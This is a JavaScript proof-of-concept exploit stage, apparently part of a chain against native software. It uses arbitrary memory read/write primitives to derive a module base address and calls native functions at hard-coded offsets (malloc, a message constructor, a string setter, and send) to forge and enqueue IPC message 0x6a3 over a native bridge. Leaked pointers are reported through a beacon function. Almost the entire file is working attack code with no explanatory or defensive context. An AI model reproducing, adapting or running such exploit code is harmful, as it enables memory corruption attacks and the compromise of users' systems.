// probe515 — native bridge 0x6a3, single send round.
// R0 module malloc(0x240). R1 ctor + null String + null UserData + send, all in
// one round, so the message is enqueued before the next stack re-capture.
const MSG = 0x6a3;
let S = 0, str = 0, ud = 0, enc = 0;
let base = 0n, WP = 0n, conn = 0n;
function u64at(a) { try { return BigInt.asUintN(64, read64(Number(a))); } catch (e) { return 0n; } }
function poc_prepare() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = u64at(base + 0x336e268n); conn = u64at(WP + 0x20n);
  } catch (e) { beacon('P515ERR', String(e)); }
  S = malloc(8); write64(S, 0n);
  str = malloc(8); write64(str, 0n);
  ud = malloc(8); write64(ud, 0n);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P515R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ address: Number(base) + 0x325e70, args: [0x240, 0, 0, 0, 0, 0], tag: 'malloc' }, ER];
  if (R === 1) {
    if (enc < 0x1000 || conn < 0x1000n) { beacon('P515NO', `enc=0x${enc.toString(16)}|conn=0x${conn.toString(16)}`); return [ER]; }
    return [
      { address: Number(base) + 0x710dc0, args: [enc, MSG, 0, 0, 0, 0], tag: 'ctor' },
      { address: Number(base) + 0x708330, args: [enc, str, 0, 0, 0, 0], tag: 'str' },
      { address: Number(base) + 0x71ad10, args: [ud, enc, 0, 0, 0, 0], tag: 'ud' },
      { address: Number(base) + 0x70b210, args: [Number(conn), S, 0, 0, 0, 0], tag: 'send' },
      ER];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { enc = n(v[1]); if (enc > 0) write64(S, BigInt(enc)); beacon('P515M', `enc=0x${enc.toString(16)}`); return false; }
  if (R === 1) { beacon('P515B', `ctor=${n(v[1])}|str=${n(v[2])}|ud=${n(v[3])}|send=${n(v[4])}`); return false; }
  if (R === 2) { let a = -1n; try { a = u64at(S); } catch (e) {} beacon('P515', `Sstar=0x${a.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
